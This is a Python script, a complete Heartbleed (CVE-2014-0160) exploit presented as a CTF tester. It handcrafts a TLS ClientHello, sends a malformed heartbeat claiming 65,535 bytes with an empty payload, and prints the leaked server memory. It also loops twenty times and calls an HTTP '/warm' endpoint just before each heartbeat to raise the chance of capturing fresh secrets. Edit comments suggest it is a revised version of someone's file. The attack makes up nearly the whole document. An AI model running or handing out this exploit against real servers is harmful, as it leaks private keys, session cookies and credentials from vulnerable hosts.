#!/usr/bin/env python3
"""
(unchanged docstring)
"""
import argparse
import select
import socket
import sys
import time
from typing import Optional, Tuple
from anyio import sleep  # (still unused in your original)

# ---------------------------------------------------------------------------
# Utilities
# ---------------------------------------------------------------------------

def h2b(hex_multiline: str) -> bytes:
    compact = "".join(hex_multiline.split())
    return bytes.fromhex(compact)

def hexdump(data: bytes, width: int = 16) -> str:
    lines = []
    for off in range(0, len(data), width):
        chunk = data[off: off + width]
        hexpart = " ".join(f"{b:02X}" for b in chunk).ljust(width * 3 - 1)
        asciipart = "".join(chr(b) if 32 <= b <= 126 else "." for b in chunk)
        lines.append(f"{off:04x}: {hexpart}  {asciipart}")
    return "\n".join(lines)

def hex_to_ascii_only(data: bytes):
    lines = []
    for off in range(0, len(data), 16):
        chunk = data[off: off + 16]
        asciipart = "".join(chr(b) if 32 <= b <= 126 else "." for b in chunk)
        lines.append(asciipart)
    return "".join(lines)

def recvall(sock: socket.socket, length: int, timeout: float = 5.0) -> Optional[bytes]:
    end_time = time.time() + timeout
    data = bytearray()
    remain = length
    while remain > 0:
        rtime = end_time - time.time()
        if rtime <= 0:
            return None
        r, _, _ = select.select([sock], [], [], min(5.0, rtime))
        if sock in r:
            chunk = sock.recv(remain)
            if not chunk:
                return None
            data += chunk
            remain -= len(chunk)
    return bytes(data)

def recv_tls_record(sock: socket.socket, timeout: float = 5.0) -> Tuple[Optional[int], Optional[int], Optional[bytes]]:
    hdr = recvall(sock, 5, timeout)
    if hdr is None:
        print("[!] EOF/timeout receiving record header")
        return None, None, None
    typ = hdr[0]
    ver = int.from_bytes(hdr[1:3], "big")
    ln  = int.from_bytes(hdr[3:5], "big")
    payload = recvall(sock, ln, timeout)
    if payload is None:
        print("[!] EOF/timeout receiving record payload")
        return None, None, None
    print(f"[<] TLS record: type=0x{typ:02x} ver=0x{ver:04x} len={len(payload)}")
    return typ, ver, payload

# ---------------------------------------------------------------------------
# TLS messages (hex blobs)
# ---------------------------------------------------------------------------
CLIENT_HELLO = h2b(
    """
    16 03 02 00 dc 01 00 00 d8 03 02 53 43 5b 90 9d 9b 72 0b bc
    0c bc 2b 92 a8 48 97 cf bd 39 04 cc 16 0a 85 03 90 9f 77 04
    33 d4 de 00 00 66 c0 14 c0 0a c0 22 c0 21 00 39 00 38 00 88
    00 87 c0 0f c0 05 00 35 00 84 c0 12 c0 08 c0 1c c0 1b 00 16
    00 13 c0 0d c0 03 00 0a c0 13 c0 09 c0 1f c0 1e 00 33 00 32
    00 9a 00 99 00 45 00 44 c0 0e c0 04 00 2f 00 96 00 41 c0 11
    c0 07 c0 0c c0 02 00 05 00 04 00 15 00 12 00 09 00 14 00 11
    00 08 00 06 00 03 00 ff 01 00 00 49 00 0b 00 04 03 00 01 02
    00 0a 00 34 00 32 00 0e 00 0d 00 19 00 0b 00 0c 00 18 00 09
    00 0a 00 16 00 17 00 08 00 06 00 07 00 14 00 15 00 04 00 05
    00 12 00 13 00 01 00 02 00 03 00 0f 00 10 00 11 00 23 00 00
    00 0f 00 01 01
    """
)

# Your original HB body kept as-is (claims big length, empty payload)
HEARTBEAT_MSG_BODY = b"\x01\xFF\xFF"

# ---------------------------------------------------------------------------
# NEW: plain HTTP warmer on port 80
# ---------------------------------------------------------------------------
def warm_http(host: str, port: int = 80, path: str = "/warm", timeout: float = 1.0) -> None:
    """
    Hit http://host:port/warm quickly over plain TCP.
    We just need the handler to run; ignore response body.
    """
    try:
        with socket.create_connection((host, port), timeout=timeout) as ws:
            req = f"GET {path} HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\n\r\n".encode()
            ws.sendall(req)
            # drain a little then close
            try:
                ws.recv(256)
            except Exception:
                pass
    except Exception:
        # best-effort warmer; failures shouldn't abort the main flow
        pass

# ---------------------------------------------------------------------------
# Exploit flow
# ---------------------------------------------------------------------------
def send_client_hello(sock: socket.socket) -> None:
    print("[>] Sending ClientHello…")
    sock.sendall(CLIENT_HELLO)

def wait_for_server_hello_done(sock: socket.socket) -> Optional[int]:
    last_ver = None
    print("[ ] Waiting for ServerHello…")
    while True:
        typ, ver, pay = recv_tls_record(sock, timeout=10.0)
        if typ is None:
            print("[!] Server closed connection or timed out before ServerHelloDone")
            return None
        last_ver = ver
        if typ == 0x16 and len(pay) >= 1 and pay[0] == 0x0E:  # ServerHelloDone
            print("[+] Got ServerHelloDone")
            return last_ver

def build_heartbeat_record(tls_version: int) -> bytes:
    content_type = b"\x18"  # Heartbeat
    ver_bytes = tls_version.to_bytes(2, "big")
    payload = HEARTBEAT_MSG_BODY
    rec_len = len(payload).to_bytes(2, "big")
    return content_type + ver_bytes + rec_len + payload

def send_heartbeat_and_read(sock: socket.socket, tls_version: int, dump_path: Optional[str]) -> bool:
    hb_record = build_heartbeat_record(tls_version)
    print(f"[>] Sending malformed Heartbeat (ver=0x{tls_version:04x})…")
    sock.sendall(hb_record)
    while True:
        typ, ver, pay = recv_tls_record(sock, timeout=10.0)
        if typ is None:
            print("[!] No heartbeat response received — likely not vulnerable (or filtered)")
            return False
        if typ == 0x18:  # Heartbeat
            print("[+] Received Heartbeat response")
            print(hex_to_ascii_only(pay))
        if typ == 0x15:  # Alert
            print("[ ] Received TLS Alert — likely not vulnerable")
            return False

# (kept from your file; unused now)
import requests
def warm_https_requests(host, port=8443):
    requests.get(f"https://{host}:{port}/warm",
                 headers={"Connection":"close"},
                 verify=False, timeout=4.0)

# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------
def main() -> int:
    ap = argparse.ArgumentParser(description="Heartbleed (CVE-2014-0160) CTF tester — authorized use only")
    ap.add_argument("host", help="target hostname or IP")
    ap.add_argument("-p", "--port", type=int, default=443, help="target TCP port (default: 443)")
    ap.add_argument("--timeout", type=float, default=5.0, help="socket timeout in seconds (default: 5)")
    ap.add_argument("--dump", metavar="FILE", help="save raw heartbeat response payload to FILE")
    # NEW: allow changing the warm port; default 80 as requested
    ap.add_argument("--warm-port", type=int, default=80, help="HTTP port for /warm (default: 80)")
    args = ap.parse_args()

    addr = (args.host, args.port)
    print(f"[*] Connecting to {addr[0]}:{addr[1]} …")

    for i in range(20):
        with socket.create_connection(addr, timeout=args.timeout) as s:
            send_client_hello(s)
            ver = wait_for_server_hello_done(s)
            if ver is None:
                return 2

            # >>> WARM ON PORT 80 RIGHT BEFORE HEARTBEAT <<<
            warm_http(args.host, port=args.warm_port, path="/warm", timeout=0.6)
            time.sleep(0.05)  # tiny gap

            vulnerable = send_heartbeat_and_read(s, ver, args.dump)
            # return 0 if vulnerable else 1

if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print("\n[!] Interrupted by user")
        sys.exit(130)
